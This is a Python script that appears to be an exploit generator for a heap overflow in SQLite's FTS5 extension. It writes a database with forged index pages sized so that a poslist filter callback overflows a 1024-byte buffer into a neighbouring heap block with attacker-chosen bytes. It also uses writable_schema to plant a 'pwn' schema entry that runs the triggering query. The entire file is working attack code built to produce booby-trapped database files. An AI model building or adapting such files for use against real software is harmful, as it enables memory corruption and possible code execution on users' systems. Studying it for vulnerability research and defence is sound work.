#!/usr/bin/env python3
"""gen_pw.py - fce5d43893 in bin 1024: forge tx's poslist so that the
fts5PoslistFilterCallback overflow (pBuf nSpace=1024) starts right after the
buffer, aimed at a 1024-byte XZone neighbour (e.g. a live Vdbe aOp, req 1000).

Base: agents/fts5-filter/gen_over.py (bin 4096 version).
Here nPos = 1016 -> fts5SegiterPoslist calls fts5BufferGrow(nPos+8=1024) ->
nSpace = 1024 (bin 1024).  The appended stream is:
  - page 1 (1 declared byte)           -> 9 appended
  - 112 tiny pages (1 declared byte)   -> 9 appended each (1008)
  - 1 tiny page tuned to 7 appended    -> 7           (total 1024 = nSpace)
  - payload page: nChunk declared bytes, controlled content, appended nChunk
    (+/- overshoot) -> lands at pBuf+1024 = neighbour block offset 0.
Declared bytes = 114 + payload_len = 1016.

Usage: gen_pw.py out.db --payload-hex <hex of payload_len bytes> [--tyr 42]
                        [--npos 1016] [--query SQL]
"""
import argparse, os, sqlite3, sys

A = 0x7FFFFF00
B = 1
D = A + B
SEGID = 42
NROW = 3


def wrvar(v):
    if v < 0:
        v &= (1 << 64) - 1
    if v <= 0x7F:
        return bytes([v])
    if v > (1 << 56) - 1:
        out = [v & 0xFF]; v >>= 8
        for _ in range(8):
            out.append((v & 0x7F) | 0x80); v >>= 7
        return bytes(reversed(out))
    g = []
    while v:
        g.append(v & 0x7F); v >>= 7
    g.reverse()
    return bytes([(x | 0x80) for x in g[:-1]] + [g[-1]])


def rdvar(b, i):
    v = 0; n = 0
    while True:
        c = b[i + n]; n += 1
        if n <= 8: v = (v << 7) | (c & 0x7F)
        else: v = (v << 8) | c
        if not (c & 0x80): break
        if n >= 9: break
    return v, n


def seg_rowid(pgno):
    return (SEGID << 37) + pgno


def structure(pgno_last, segid=SEGID):
    b = bytes(4) + wrvar(1) + wrvar(1) + wrvar(1)   # cookie, nLevel, nSegment, nWriteCounter
    b += wrvar(0) + wrvar(1)                         # nMerge, nTotal
    b += wrvar(segid) + wrvar(1) + wrvar(pgno_last)  # segid, pgnoFirst, pgnoLast
    return b


def tiny_page(appended, first=0x80):
    """Regular leaf page: 1 declared chunk byte, skip loop ends at `appended`
    (2..9).  Content bytes a[0..appended-2] have bit7 set, a[appended-1]=0."""
    assert 2 <= appended <= 9
    content = bytes([first]) + b"\x80" * (appended - 2) + b"\x00"
    return (5).to_bytes(4, "big") + content


def page1(npos=1016):
    """First leaf: header + term '0a' + rowid delta 1 + nSz varint + 1 declared
    chunk byte.  szLeaf = iLeafOffset+1 = 11; a[szLeaf]=0x04 is the pgidx
    varint (iTermOff=4) required by fts5LeafSeek, and doubles as the 2nd
    chunk byte for the callback skip: appended = [0x80, 0x04] (2 bytes)."""
    hdr = b"\x00\x00" + (11).to_bytes(2, "big")
    entry = b"\x02\x30\x61" + b"\x01" + wrvar(npos << 1)
    assert len(hdr) + len(entry) == 10
    return hdr + entry + bytes([0x80, 0x04])


def payload_page(payload):
    """Regular leaf page whose declared chunk = len(payload); appended = len(payload)
    (all varints self-contained inside the chunk)."""
    n = len(payload)
    return (4 + n).to_bytes(4, "big") + bytes(payload)


FILL_DECLARED = 1 + 113 + 1   # page1 + 113 tiny(9) + tiny(5) = 115 -> appended 1024


def build_pages(payload, npos=1016, fill=(2, 113, 5)):
    """fill = (page1_appended, n_tiny9, extra_tiny_appended). Default fills
    exactly 1024 appended bytes with 115 declared bytes."""
    p1, n9, xa = fill
    payload_len = npos - (1 + n9 + 1)
    assert 0 < payload_len <= npos
    assert p1 + 9 * n9 + xa == 1024, (p1, n9, xa)
    pages = [page1(npos)]
    pages += [tiny_page(9) for _ in range(n9)]
    pages.append(tiny_page(xa))
    pay = bytes(payload[:payload_len]).ljust(payload_len, b"\x00")
    pages.append(payload_page(pay))
    return pages


def parse_leaf2(b):
    nn = len(b); sz = (b[2] << 8) | b[3]
    i = sz; offs = []; cur = 0
    while i < nn:
        v, n = rdvar(b, i); i += n; cur += v; offs.append(cur)
    terms = []; prev = b""
    for ti, off in enumerate(offs):
        i = off
        if ti == 0:
            nNew, n = rdvar(b, i); i += n; term = b[i:i+nNew]; i += nNew
        else:
            nKeep, n = rdvar(b, i); i += n
            nNew, n = rdvar(b, i); i += n
            term = prev[:nKeep] + b[i:i+nNew]; i += nNew
        prev = term
        end = offs[ti + 1] if ti + 1 < len(offs) else sz
        entries = []; rowid = 0
        while i < end:
            estart = i
            d, n = rdvar(b, i); i += n; rowid += d
            s, n = rdvar(b, i); i += n
            npos = s >> 1; nsize = s & 1
            entries.append((estart, rowid, npos, nsize, i, i + npos))
            i += npos
        terms.append((term, entries))
    return sz, offs, terms


def make_ty(con, tname="ty", R=42, pgsz=65536):
    """Same table as fts5-filter/xzone-exploit make_table + corrupt_table."""
    con.execute("CREATE VIRTUAL TABLE %s USING fts5(c0, content='')" % tname)
    con.execute("INSERT INTO %s(%s,rank) VALUES('pgsz', %d)" % (tname, tname, pgsz))
    items = []
    for i in range(1, R + 1):
        s = i * D
        items.append((s, 'aa ab'))
        items.append((s + A, 'aa'))
    items.append(((R + 1) * D, 'ab'))
    for rid, txt in sorted(items):
        con.execute("INSERT INTO %s(rowid,c0) VALUES(?,?)" % tname, (rid, txt))
    con.commit()
    rows = list(con.execute("SELECT id, block FROM %s WHERE id > 16 ORDER BY id" % (tname + "_data")))
    npatched = 0
    for id_, b in rows:
        b = bytearray(b)
        sz, offs, terms = parse_leaf2(bytes(b))
        for term, entries in terms:
            if term not in (b'0aa', b'0ab'): continue
            for (estart, rowid, npos, nsize, poff, pend) in entries:
                if npos == 1:
                    b[poff] = 0x01; npatched += 1
        con.execute("UPDATE %s SET block=? WHERE id=?" % (tname + "_data"), (bytes(b), id_))
    con.commit()
    return npatched


def add_trap(con, query):
    con.execute("CREATE VIEW pwn AS SELECT 1 AS z")
    con.execute("PRAGMA writable_schema=ON")
    con.execute("INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,?)",
                ("CREATE TABLE IF NOT EXISTS pwn AS %s" % query,))
    con.commit()


DEFAULT_QUERY = ("SELECT count(*) FROM n CROSS JOIN ty('a*') AS y "
                 "CROSS JOIN tx('c0 : a') AS x")


def build(out, payload, tyr=42, npos=1016, query=None, pagesize=1024):
    if os.path.exists(out): os.remove(out)
    con = sqlite3.connect(out)
    con.execute("PRAGMA page_size=%d" % pagesize)
    con.execute("CREATE VIRTUAL TABLE tx USING fts5(c0, c1)")
    con.execute("INSERT INTO tx(c0,c1) VALUES('a','x')")
    con.commit()
    con.execute("CREATE TABLE n(x)")
    con.executemany("INSERT INTO n VALUES(?)", [(i,) for i in range(NROW)])
    con.commit()
    if tyr > 0: make_ty(con, "ty", tyr)
    pages = build_pages(payload, npos)
    con.execute("DELETE FROM tx_idx"); con.execute("DELETE FROM tx_data")
    rows = [(10, structure(len(pages))), (seg_rowid(1), pages[0])]
    for i, blk in enumerate(pages[1:], start=2):
        rows.append((seg_rowid(i), blk))
    con.executemany("INSERT INTO tx_data(id, block) VALUES(?,?)", rows)
    con.commit()
    q = query or DEFAULT_QUERY
    add_trap(con, q)
    con.close()
    return pages


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("out")
    ap.add_argument("--payload-hex", default="")
    ap.add_argument("--tyr", type=int, default=42)
    ap.add_argument("--npos", type=int, default=1016)
    ap.add_argument("--query", default=None)
    a = ap.parse_args()
    payload = bytes.fromhex(a.payload_hex) if a.payload_hex else b""
    pages = build(a.out, payload, a.tyr, a.npos, a.query)
    print("built %s pages=%d payload=%d" % (a.out, len(pages), min(len(payload), a.npos - FILL_DECLARED)))


if __name__ == "__main__":
    main()
